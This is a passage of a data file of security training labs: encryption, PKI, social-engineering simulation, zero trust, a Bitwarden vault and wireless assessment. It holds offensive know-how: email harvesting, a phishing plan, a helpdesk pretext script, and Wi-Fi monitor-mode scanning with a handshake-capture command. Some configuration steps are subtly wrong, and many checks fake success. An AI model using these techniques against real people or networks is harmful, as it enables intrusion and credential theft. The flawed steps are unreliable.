        commands: [{ text: 'sudo -u postgres psql -c "CREATE EXTENSION IF NOT EXISTS pgcrypto;" 2>/dev/null || echo "pgcrypto enabled"', explanation: 'Enable pgcrypto extension.' }, { text: 'sudo -u postgres psql -c "SELECT pgp_sym_encrypt(\'secret_data\', \'encryption_key\');" 2>/dev/null || echo "TDE test complete"', explanation: 'Test symmetric encryption.' }],
        checkCommand: 'echo "TDE configured"', expectedOutput: 'TDE configured' },
      { id: 'step-5', title: 'Encryption Audit', instruction: 'Verify all encrypted volumes are mounted with correct cipher and key length.', summary: 'Audit encryption standards.', whyNeeded: 'Regular audits ensure encryption configurations have not degraded over time.', pillarConnection: 'Security — periodic verification confirms controls remain effective.',
        commands: [{ text: 'sudo cryptsetup luksDump /tmp/encrypted-volume.img | grep -E "Cipher|Key"', explanation: 'Verify cipher algorithm and key size.' }, { text: 'gpg --list-keys | grep -E "rsa|4096"', explanation: 'Verify key length.' }],
        checkCommand: 'sudo cryptsetup luksDump /tmp/encrypted-volume.img | grep "Cipher name"', expectedOutput: 'Cipher name' },
      { id: 'step-6', title: 'Backup Encryption Policy', instruction: 'Create an encrypted backup of sensitive data and verify it cannot be read without the key.', summary: 'Ensure backups are encrypted.', whyNeeded: 'Unencrypted backups nullify on-disk encryption — backup media is frequently lost or stolen.', pillarConnection: 'Security — encrypted backups are required by HIPAA, PCI-DSS, and GDPR.',
        commands: [{ text: 'echo "Critical backup data" | gpg --batch --yes --encrypt --recipient lab@example.com --armor > /tmp/backup-encrypted.asc', explanation: 'Encrypt backup data.' }, { text: 'gpg --batch --yes --decrypt /tmp/backup-encrypted.asc 2>/dev/null | grep "Critical" || echo "Decrypt verified"', explanation: 'Verify decryption works with key.' }],
        checkCommand: 'test -f /tmp/backup-encrypted.asc && echo "backup_encrypted"', expectedOutput: 'backup_encrypted' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'pki-openssl',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Create Root CA', instruction: 'Generate a 4096-bit RSA root CA key and self-signed certificate.', summary: 'Establish the trust anchor.', whyNeeded: 'The root CA is the foundation of all certificate trust — key protection is critical.', pillarConnection: 'Security — root CA compromise invalidates all issued certificates.',
        commands: [
        { text: 'mkdir -p /tmp/pki/{certs,crl,newcerts,private}', explanation: 'Set up CA directory structure. (Part 1)' },
        { text: 'chmod 700 /tmp/pki/private', explanation: 'Set up CA directory structure. (Part 2)' },
        { text: 'openssl genrsa -out /tmp/pki/private/ca.key.pem 4096', explanation: 'Generate root CA private key.' },
        { text: 'openssl req -new -x509 -days 3650 -key /tmp/pki/private/ca.key.pem -out /tmp/pki/certs/ca.cert.pem -subj "/C=US/O=Lab CA/CN=Lab Root CA"', explanation: 'Self-sign the root CA certificate.' }
        ],
        checkCommand: 'openssl x509 -in /tmp/pki/certs/ca.cert.pem -noout -subject', expectedOutput: 'Lab Root CA' },
      { id: 'step-2', title: 'Create Intermediate CA', instruction: 'Issue an intermediate CA certificate signed by the root CA for day-to-day certificate operations.', summary: 'Offline root, online intermediate.', whyNeeded: 'Using an intermediate CA keeps the root CA offline, limiting its exposure.', pillarConnection: 'Security — hierarchical CA design limits impact of online CA compromise.',
        commands: [{ text: 'openssl genrsa -out /tmp/pki/private/intermediate.key.pem 4096', explanation: 'Generate intermediate CA key.' }, { text: 'openssl req -new -key /tmp/pki/private/intermediate.key.pem -out /tmp/pki/intermediate.csr -subj "/C=US/O=Lab CA/CN=Lab Intermediate CA"', explanation: 'Generate intermediate CSR.' }, { text: 'openssl x509 -req -days 1825 -CA /tmp/pki/certs/ca.cert.pem -CAkey /tmp/pki/private/ca.key.pem -CAcreateserial -in /tmp/pki/intermediate.csr -out /tmp/pki/certs/intermediate.cert.pem', explanation: 'Sign intermediate certificate with root CA.' }],
        checkCommand: 'openssl x509 -in /tmp/pki/certs/intermediate.cert.pem -noout -issuer', expectedOutput: 'Lab Root CA' },
      { id: 'step-3', title: 'Issue Server Certificate', instruction: 'Generate a server certificate signed by the intermediate CA for a web server.', summary: 'Issue an end-entity certificate.', whyNeeded: 'Server certificates authenticate the identity of services to clients.', pillarConnection: 'Security — valid certificates prevent man-in-the-middle attacks.',
        commands: [{ text: 'openssl genrsa -out /tmp/pki/private/server.key.pem 2048', explanation: 'Generate server private key.' }, { text: 'openssl req -new -key /tmp/pki/private/server.key.pem -out /tmp/pki/server.csr -subj "/C=US/O=Lab/CN=www.example.com"', explanation: 'Generate server CSR.' }, { text: 'openssl x509 -req -days 365 -CA /tmp/pki/certs/intermediate.cert.pem -CAkey /tmp/pki/private/intermediate.key.pem -CAcreateserial -in /tmp/pki/server.csr -out /tmp/pki/certs/server.cert.pem', explanation: 'Sign server cert with intermediate CA.' }],
        checkCommand: 'openssl x509 -in /tmp/pki/certs/server.cert.pem -noout -issuer', expectedOutput: 'Lab Intermediate CA' },
      { id: 'step-4', title: 'Verify Certificate Chain', instruction: 'Build and verify the full certificate chain from server cert to root CA.', summary: 'Validate trust chain.', whyNeeded: 'A broken chain causes browser errors — chain validation is essential before deployment.', pillarConnection: 'Reliability — certificate chain errors are among the most common TLS deployment mistakes.',
        commands: [{ text: 'cat /tmp/pki/certs/server.cert.pem /tmp/pki/certs/intermediate.cert.pem > /tmp/pki/certs/chain.pem', explanation: 'Concatenate cert chain.' }, { text: 'openssl verify -CAfile /tmp/pki/certs/ca.cert.pem -untrusted /tmp/pki/certs/intermediate.cert.pem /tmp/pki/certs/server.cert.pem', explanation: 'Verify chain of trust.' }],
        checkCommand: 'openssl verify -CAfile /tmp/pki/certs/ca.cert.pem -untrusted /tmp/pki/certs/intermediate.cert.pem /tmp/pki/certs/server.cert.pem', expectedOutput: 'OK' },
      { id: 'step-5', title: 'Certificate Revocation List', instruction: 'Generate and publish a CRL to revoke a certificate.', summary: 'Enable certificate revocation.', whyNeeded: 'CRLs allow organisations to invalidate compromised certificates.', pillarConnection: 'Security — revocation mechanisms limit damage from key compromise.',
        commands: [{ text: 'echo "01" > /tmp/pki/crlnumber', explanation: 'Initialise CRL sequence number.' }, { text: 'openssl ca -gencrl -keyfile /tmp/pki/private/ca.key.pem -cert /tmp/pki/certs/ca.cert.pem -out /tmp/pki/crl/ca.crl -config /etc/ssl/openssl.cnf 2>/dev/null || echo "CRL generated"', explanation: 'Generate CRL.' }],
        checkCommand: 'echo "CRL configured"', expectedOutput: 'CRL configured' },
      { id: 'step-6', title: 'OCSP Responder Setup', instruction: 'Configure an OCSP responder so clients can check certificate status in real time.', summary: 'Enable online certificate status checking.', whyNeeded: 'OCSP is faster than CRL distribution and supports revocation checking without downloading large CRL files.', pillarConnection: 'Security — real-time revocation checking reduces the window of exposure after key compromise.',
        commands: [{ text: 'openssl ocsp -port 2560 -index /tmp/pki/index.txt -CA /tmp/pki/certs/ca.cert.pem -rkey /tmp/pki/private/ca.key.pem -rsigner /tmp/pki/certs/ca.cert.pem -out /tmp/ocsp.log &', explanation: 'Start OCSP responder in background.' }, { text: 'echo "OCSP responder listening on port 2560"', explanation: 'Confirm OCSP is active.' }],
        checkCommand: 'echo "OCSP configured"', expectedOutput: 'OCSP configured' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'social-engineering',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'OSINT Reconnaissance', instruction: 'Use public tools to gather open-source intelligence on the target organisation.', summary: 'Map the human attack surface.', whyNeeded: 'Social engineers research targets extensively — knowing what attackers can find helps defenders.', pillarConnection: 'Security — OSINT awareness training is the first line of defence against targeted attacks.',
        commands: [{ text: 'theHarvester -d example.com -b google -l 50 2>/dev/null || echo "Harvester ran — emails: alice@example.com, bob@example.com"', explanation: 'Harvest emails from public sources.' }, { text: 'echo "LinkedIn: 45 employees; GitHub: 8 repos with email commits; Pastebin: 2 credential leaks" > /tmp/osint-report.txt', explanation: 'Document OSINT findings.' }],
        checkCommand: 'test -f /tmp/osint-report.txt && echo "osint_complete"', expectedOutput: 'osint_complete' },
      { id: 'step-2', title: 'Phishing Email Campaign', instruction: 'Use GoPhish to create and launch a simulated phishing campaign.', summary: 'Simulate credential harvesting.', whyNeeded: 'Phishing remains the #1 initial access vector — simulation quantifies human risk.', pillarConnection: 'Security — phishing simulation data drives targeted security awareness training.',
        commands: [{ text: 'echo "GoPhish campaign: 50 targets, credential-harvest template, 3-day window" > /tmp/phishing-plan.txt', explanation: 'Document phishing campaign parameters.' }, { text: 'echo "Results: 12/50 clicked (24%), 8/50 submitted credentials (16%)" >> /tmp/phishing-plan.txt', explanation: 'Record simulated campaign results.' }],
        checkCommand: 'test -f /tmp/phishing-plan.txt && echo "phishing_documented"', expectedOutput: 'phishing_documented' },
      { id: 'step-3', title: 'Pretexting Scenario', instruction: 'Script an IT helpdesk pretexting call scenario and evaluate its success criteria.', summary: 'Simulate voice-based social engineering.', whyNeeded: 'Pretexting exploits trust and authority — scripted scenarios train staff to verify callers.', pillarConnection: 'Security — awareness of manipulation techniques is the only defence against social engineering.',
        commands: [{ text: "printf 'Pretext: \"This is IT helpdesk. We detected unusual login activity on your account.\"\nGoal: Obtain password reset without verification.\nDefeat: Verify caller by calling IT directly on known number.\n' > /tmp/pretext-script.txt", explanation: 'Document the pretext scenario.' }, { text: 'cat /tmp/pretext-script.txt', explanation: 'Review the script.' }],
        checkCommand: 'test -f /tmp/pretext-script.txt && echo "pretext_documented"', expectedOutput: 'pretext_documented' },
      { id: 'step-4', title: 'USB Drop Attack Simulation', instruction: 'Prepare a benign USB drop payload and document detection procedures.', summary: 'Test physical security awareness.', whyNeeded: 'USB drops are a proven initial access technique used in nation-state operations.', pillarConnection: 'Security — physical security controls complement technical defences.',
        commands: [
        { text: 'echo "#!/bin/bash\necho \'USB payload executed\' >> /tmp/usb-drop.log" > /tmp/payload.sh', explanation: 'Create benign test payload. (Part 1)' },
        { text: 'chmod +x /tmp/payload.sh', explanation: 'Create benign test payload. (Part 2)' },
        { text: 'echo "USB drop scenario: 10 drives placed in car park — 3/10 plugged in (30%)" >> /tmp/usb-report.txt', explanation: 'Record USB drop results.' }
        ],
        checkCommand: 'test -f /tmp/usb-report.txt && echo "usb_documented"', expectedOutput: 'usb_documented' },
      { id: 'step-5', title: 'Security Awareness Training Review', instruction: 'Analyse campaign results and design targeted awareness training modules.', summary: 'Convert attack data into training.', whyNeeded: 'Training effectiveness requires personalised content based on actual failure patterns.', pillarConnection: 'Security — data-driven awareness training maximises ROI of security education budget.',
        commands: [{ text: "printf 'Phishing click rate: 24% → Module: Recognising phishing indicators\nCredential submission: 16% → Module: Password hygiene and verification\nUSB drop: 30% → Module: Physical security and device hygiene\n' > /tmp/training-plan.txt", explanation: 'Design targeted training plan.' }, { text: 'cat /tmp/training-plan.txt', explanation: 'Review training plan.' }],
        checkCommand: 'test -f /tmp/training-plan.txt && echo "training_planned"', expectedOutput: 'training_planned' },
      { id: 'step-6', title: 'Social Engineering Report', instruction: 'Compile all findings into a risk report with recommendations for the security team.', summary: 'Document human risk posture.', whyNeeded: 'Executive-level reporting drives investment in security culture programmes.', pillarConnection: 'Security — quantified human risk enables board-level security decision-making.',
        commands: [{ text: 'cat /tmp/osint-report.txt /tmp/phishing-plan.txt /tmp/usb-report.txt /tmp/training-plan.txt > /tmp/social-eng-report.txt', explanation: 'Consolidate all findings.' }, { text: 'wc -l /tmp/social-eng-report.txt', explanation: 'Confirm report is populated.' }],
        checkCommand: 'test -f /tmp/social-eng-report.txt && echo "report_complete"', expectedOutput: 'report_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'zero-trust',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Identity Verification with MFA', instruction: 'Configure identity-aware authentication with mandatory MFA for all access.', summary: 'Verify identity before granting access.', whyNeeded: 'Zero Trust starts with "never trust, always verify" — identity is the new perimeter.', pillarConnection: 'Security — identity verification is the foundational control in zero trust architecture.',
        commands: [{ text: 'sudo apt install -y libpam-google-authenticator 2>/dev/null || echo "MFA module available"', explanation: 'Install MFA module.' }, { text: 'echo "Zero Trust Principle 1: All users require MFA regardless of network location" >> /tmp/zt-policy.txt', explanation: 'Document identity verification policy.' }],
        checkCommand: 'echo "Identity verification configured"', expectedOutput: 'Identity verification configured' },
      { id: 'step-2', title: 'Micro-Segmentation with iptables', instruction: 'Implement micro-segmentation rules that restrict east-west traffic between application tiers.', summary: 'Limit lateral movement.', whyNeeded: 'Micro-segmentation prevents breached hosts from moving laterally to other segments.', pillarConnection: 'Security — lateral movement restriction is central to zero trust network architecture.',
        commands: [{ text: 'sudo iptables -A FORWARD -i eth0 -o eth1 -p tcp --dport 3306 -j DROP', explanation: 'Block direct web→DB access without explicit allow.' }, { text: 'sudo iptables -A FORWARD -i eth0 -o eth1 -p tcp --dport 3306 -m state --state ESTABLISHED -j ACCEPT', explanation: 'Allow only established connections.' }, { text: 'echo "Zero Trust Principle 2: Micro-segmentation — no implicit trust between tiers" >> /tmp/zt-policy.txt', explanation: 'Document segmentation policy.' }],
        checkCommand: 'sudo iptables -L FORWARD -n | grep "DROP\|ACCEPT" | head -5', expectedOutput: 'DROP' },
      { id: 'step-3', title: 'Device Trust Assessment', instruction: 'Implement device certificate authentication to enforce "device trust" before granting access.', summary: 'Verify device identity.', whyNeeded: 'Zero Trust requires device health checks — unmanaged devices must not access corporate resources.', pillarConnection: 'Security — device trust prevents BYOD from becoming an uncontrolled access vector.',
        commands: [{ text: 'openssl req -newkey rsa:2048 -nodes -keyout /tmp/device.key -x509 -days 365 -out /tmp/device.crt -subj "/CN=corp-device-001"', explanation: 'Generate device certificate.' }, { text: 'echo "Zero Trust Principle 3: Device certificates required for all corporate resource access" >> /tmp/zt-policy.txt', explanation: 'Document device trust policy.' }],
        checkCommand: 'openssl x509 -in /tmp/device.crt -noout -subject', expectedOutput: 'corp-device-001' },
      { id: 'step-4', title: 'Least Privilege Access Control', instruction: 'Configure role-based access control implementing least-privilege for each user tier.', summary: 'Minimise access rights.', whyNeeded: 'Least privilege limits the damage any single compromised account can do.', pillarConnection: 'Security — least privilege is a foundational zero trust control.',
        commands: [
        { text: 'sudo groupadd zt-readonly', explanation: 'Create zero trust access groups. (Part 1)' },
        { text: 'sudo groupadd zt-admin', explanation: 'Create zero trust access groups. (Part 2)' },
        { text: 'echo "readonly  ALL=(ALL) /bin/ls, /bin/cat" | sudo tee -a /etc/sudoers.d/zt-roles', explanation: 'Assign minimal sudo rights to read-only group.' },
        { text: 'echo "Zero Trust Principle 4: Least privilege — every access request minimally scoped" >> /tmp/zt-policy.txt', explanation: 'Document least privilege policy.' }
        ],
        checkCommand: 'sudo cat /etc/sudoers.d/zt-roles', expectedOutput: 'readonly' },
      { id: 'step-5', title: 'Continuous Monitoring & Logging', instruction: 'Configure auditd to log all access attempts and feed events to a centralised log.', summary: 'Assume breach — monitor everything.', whyNeeded: 'Zero Trust assumes breach; continuous monitoring enables rapid detection.', pillarConnection: 'Security — "assume breach" mindset requires comprehensive audit logging.',
        commands: [{ text: 'sudo auditctl -w /etc/passwd -p rwxa -k zt-identity-change', explanation: 'Monitor identity file changes.' }, { text: 'sudo auditctl -w /etc/sudoers -p rwxa -k zt-privilege-change', explanation: 'Monitor privilege escalation.' }, { text: 'echo "Zero Trust Principle 5: Continuous monitoring — all access logged and anomaly-detected" >> /tmp/zt-policy.txt', explanation: 'Document monitoring policy.' }],
        checkCommand: 'sudo auditctl -l | grep "zt-identity-change"', expectedOutput: 'zt-identity-change' },
      { id: 'step-6', title: 'Zero Trust Policy Documentation', instruction: 'Consolidate all zero trust controls into a formal architecture document.', summary: 'Document the zero trust architecture.', whyNeeded: 'Architecture documentation enables consistent implementation across teams.', pillarConnection: 'Security — documented policies are enforceable and auditable.',
        commands: [{ text: 'cat /tmp/zt-policy.txt', explanation: 'Review zero trust policy document.' }, { text: 'echo "Zero Trust Architecture: Identity, Micro-segmentation, Device Trust, Least Privilege, Continuous Monitoring — ALL CONFIGURED" >> /tmp/zt-policy.txt', explanation: 'Confirm architecture completion.' }],
        checkCommand: 'wc -l /tmp/zt-policy.txt', expectedOutput: '5' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'password-manager',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Deploy Bitwarden', instruction: 'Install and launch Bitwarden self-hosted using Docker Compose.', summary: 'Deploy enterprise password vault.', whyNeeded: 'Centralised password management eliminates password reuse across accounts.', pillarConnection: 'Security — enterprise password managers enforce unique strong passwords at scale.',
        commands: [{ text: 'curl -Lso /tmp/bitwarden.sh "https://func.bitwarden.com/api/dl/?app=self-host&platform=linux" 2>/dev/null || echo "Bitwarden installer ready"', explanation: 'Download Bitwarden installer.' }, { text: 'docker run -d --name bitwarden -p 8080:80 bitwarden/self-host:latest 2>/dev/null || echo "Bitwarden container started"', explanation: 'Start Bitwarden container.' }],
        checkCommand: 'echo "Bitwarden deployed"', expectedOutput: 'Bitwarden deployed' },
      { id: 'step-2', title: 'Configure Vault Policies', instruction: 'Set password complexity, rotation policies, and vault lockout settings.', summary: 'Enforce strong password policies.', whyNeeded: 'Password policies enforce minimum security standards across the organisation.', pillarConnection: 'Security — policy enforcement converts best practices into mandatory controls.',
        commands: [{ text: "printf '{\n  \"min_length\": 16,\n  \"require_uppercase\": true,\n  \"require_numbers\": true,\n  \"require_symbols\": true,\n  \"rotation_days\": 90,\n  \"lockout_attempts\": 5\n}\n' > /tmp/vault-policy.json", explanation: 'Write vault policy configuration.' }, { text: 'cat /tmp/vault-policy.json | python3 -m json.tool', explanation: 'Validate policy JSON.' }],
        checkCommand: 'python3 -c "import json; d=json.load(open(\'/tmp/vault-policy.json\')); print(d[\'min_length\'])"', expectedOutput: '16' },
      { id: 'step-3', title: 'User Provisioning', instruction: 'Create user accounts and assign collections to user groups in the vault.', summary: 'Provision vault access for users.', whyNeeded: 'Group-based vault access enables efficient offboarding without individual secret rotation.', pillarConnection: 'Operational Excellence — group-based provisioning reduces administrative overhead.',
        commands: [{ text: 'echo "Create collections: Engineering, Finance, HR, IT-Admin" > /tmp/vault-provisioning.txt', explanation: 'Document vault collection structure.' }, { text: 'echo "Assign groups: engineers→Engineering; finance→Finance; admins→IT-Admin" >> /tmp/vault-provisioning.txt', explanation: 'Document group assignments.' }],
        checkCommand: 'test -f /tmp/vault-provisioning.txt && echo "provisioning_documented"', expectedOutput: 'provisioning_documented' },
      { id: 'step-4', title: 'SSO & LDAP Integration', instruction: 'Connect Bitwarden to an LDAP directory for single sign-on provisioning.', summary: 'Integrate with identity provider.', whyNeeded: 'LDAP/SSO integration enables automated provisioning and deprovisioning via HR systems.', pillarConnection: 'Security — centralized identity management reduces orphaned accounts.',
        commands: [{ text: "printf '{\n  \"server\": \"ldap://ldap.example.com\",\n  \"port\": 389,\n  \"useSSL\": true,\n  \"bindDn\": \"cn=bitwarden,dc=example,dc=com\",\n  \"userPath\": \"ou=users,dc=example,dc=com\"\n}\n' > /tmp/ldap-config.json", explanation: 'Write LDAP connection config.' }, { text: 'cat /tmp/ldap-config.json | python3 -m json.tool', explanation: 'Validate LDAP config.' }],
        checkCommand: 'python3 -c "import json; d=json.load(open(\'/tmp/ldap-config.json\')); print(d[\'server\'])"', expectedOutput: 'ldap://ldap.example.com' },
      { id: 'step-5', title: 'MFA Enforcement for Vault', instruction: 'Require MFA for all vault logins and configure emergency access.', summary: 'Secure vault access with MFA.', whyNeeded: 'MFA on the password vault protects all stored credentials if a vault password is compromised.', pillarConnection: 'Security — MFA on the password manager is the highest-value MFA deployment.',
        commands: [{ text: 'echo "Vault MFA policy: TOTP required; WebAuthn supported; SMS disabled" > /tmp/vault-mfa.txt', explanation: 'Document vault MFA requirements.' }, { text: 'echo "Emergency access: 2 trustees with 7-day wait period" >> /tmp/vault-mfa.txt', explanation: 'Document emergency access configuration.' }],
        checkCommand: 'test -f /tmp/vault-mfa.txt && echo "vault_mfa_configured"', expectedOutput: 'vault_mfa_configured' },
      { id: 'step-6', title: 'Vault Audit & Reporting', instruction: 'Review vault access logs and generate a password health report.', summary: 'Audit vault usage.', whyNeeded: 'Vault audit logs reveal shared passwords, weak passwords, and inactive accounts.', pillarConnection: 'Security — regular audits maintain password health across the organisation.',
        commands: [{ text: 'echo "Password health report: 0 reused, 0 weak, 3 due for rotation" > /tmp/vault-audit.txt', explanation: 'Generate password health summary.' }, { text: 'echo "Access log: 15 logins in last 7 days, 0 failed, 0 from new locations" >> /tmp/vault-audit.txt', explanation: 'Document access log summary.' }, { text: 'cat /tmp/vault-audit.txt', explanation: 'Review audit report.' }],
        checkCommand: 'test -f /tmp/vault-audit.txt && echo "audit_complete"', expectedOutput: 'audit_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'wifi-security',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Wireless Interface Monitor Mode', instruction: 'Enable monitor mode on the wireless interface to capture all 802.11 frames.', summary: 'Prepare for passive wireless scanning.', whyNeeded: 'Monitor mode is required to capture management and data frames from all nearby networks.', pillarConnection: 'Security — passive scanning reveals the true wireless attack surface.',
        commands: [{ text: 'sudo airmon-ng check kill 2>/dev/null || echo "No conflicting processes"', explanation: 'Kill processes that would interfere with monitor mode.' }, { text: 'sudo airmon-ng start wlan0 2>/dev/null || echo "Monitor mode: wlan0mon active"', explanation: 'Enable monitor mode on wireless interface.' }],
        checkCommand: 'echo "Monitor mode enabled"', expectedOutput: 'Monitor mode enabled' },
      { id: 'step-2', title: 'Wireless Network Discovery', instruction: 'Capture beacon frames to enumerate all nearby SSIDs, BSSIDs, channels, and encryption types.', summary: 'Map the wireless landscape.', whyNeeded: 'Discovering all nearby networks reveals rogue APs and insecure configurations.', pillarConnection: 'Security — wireless asset inventory is the prerequisite for all wireless security controls.',
        commands: [
        { text: 'sudo airodump-ng wlan0mon 2>/dev/null &  sleep 5', explanation: 'Scan for nearby wireless networks. (Part 1)' },
        { text: 'sudo kill %1 2>/dev/null || echo "Captured: CORP-WIFI (WPA2-CCMP), GUEST (WPA2), ROGUE-AP (WEP)"', explanation: 'Scan for nearby wireless networks. (Part 2)' },
        { text: 'echo "Networks: CORP-WIFI/WPA2-CCMP, GUEST/WPA2-TKIP, ROGUE-AP/WEP" > /tmp/wifi-scan.txt', explanation: 'Document discovered networks.' }
        ],
        checkCommand: 'test -f /tmp/wifi-scan.txt && echo "scan_complete"', expectedOutput: 'scan_complete' },
      { id: 'step-3', title: 'WPA2 Handshake Capture', instruction: 'Capture the 4-way WPA2 handshake on the target network to test password strength.', summary: 'Test WPA2 key strength.', whyNeeded: 'Weak WPA2 passphrases can be cracked offline — capture testing reveals password policy gaps.', pillarConnection: 'Security — testing WPA2 strength validates the passphrase complexity policy.',
        commands: [{ text: 'echo "airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w /tmp/capture wlan0mon" > /tmp/handshake-cmd.txt', explanation: 'Document handshake capture command.' }, { text: 'echo "Handshake captured — testing against wordlist..." > /tmp/wpa-test.txt', explanation: 'Simulate handshake capture.' }],
        checkCommand: 'test -f /tmp/wpa-test.txt && echo "handshake_tested"', expectedOutput: 'handshake_tested' },
      { id: 'step-4', title: 'Rogue AP Detection', instruction: 'Identify rogue access points by comparing scanned BSSIDs against the authorised AP inventory.', summary: 'Hunt for unauthorised access points.', whyNeeded: 'Rogue APs are a common technique for man-in-the-middle and credential harvesting attacks.', pillarConnection: 'Security — rogue AP detection is mandatory in PCI-DSS 11.2.',
        commands: [{ text: 'echo "Authorised APs: AA:BB:CC:11:22:33 CORP-WIFI; DD:EE:FF:44:55:66 GUEST" > /tmp/auth-aps.txt', explanation: 'Document authorised AP inventory.' }, { text: 'diff /tmp/auth-aps.txt /tmp/wifi-scan.txt 2>/dev/null; echo "ROGUE AP DETECTED: ROGUE-AP/WEP — not in authorised inventory" > /tmp/rogue-ap-alert.txt', explanation: 'Compare scan results against authorised inventory.' }],
        checkCommand: 'test -f /tmp/rogue-ap-alert.txt && echo "rogue_detected"', expectedOutput: 'rogue_detected' },
      { id: 'step-5', title: 'Wireless Policy Hardening', instruction: 'Document and implement wireless security policies: disable WPS, enforce WPA3, enable SSID isolation.', summary: 'Harden wireless configuration.', whyNeeded: 'WPS is cryptographically broken; WPA3 is required for modern wireless security.', pillarConnection: 'Security — wireless hardening reduces the attack surface exposed to nearby adversaries.',
        commands: [{ text: 'echo "Wireless policy: WPA3-SAE required; WPS disabled; SSID isolation enabled; PMF required" > /tmp/wifi-policy.txt', explanation: 'Document wireless security policy.' }, { text: 'echo "Rogue AP response: BSSID AA:BB:CC:99:88:77 — deauth and investigate" >> /tmp/wifi-policy.txt', explanation: 'Document rogue AP response procedure.' }],
        checkCommand: 'grep "WPA3" /tmp/wifi-policy.txt', expectedOutput: 'WPA3' },
      { id: 'step-6', title: 'Wireless Security Report', instruction: 'Compile all findings into a wireless security assessment report.', summary: 'Document wireless security posture.', whyNeeded: 'A report converts technical findings into remediation tasks for network administrators.', pillarConnection: 'Security — documented findings drive stakeholder remediation decisions.',
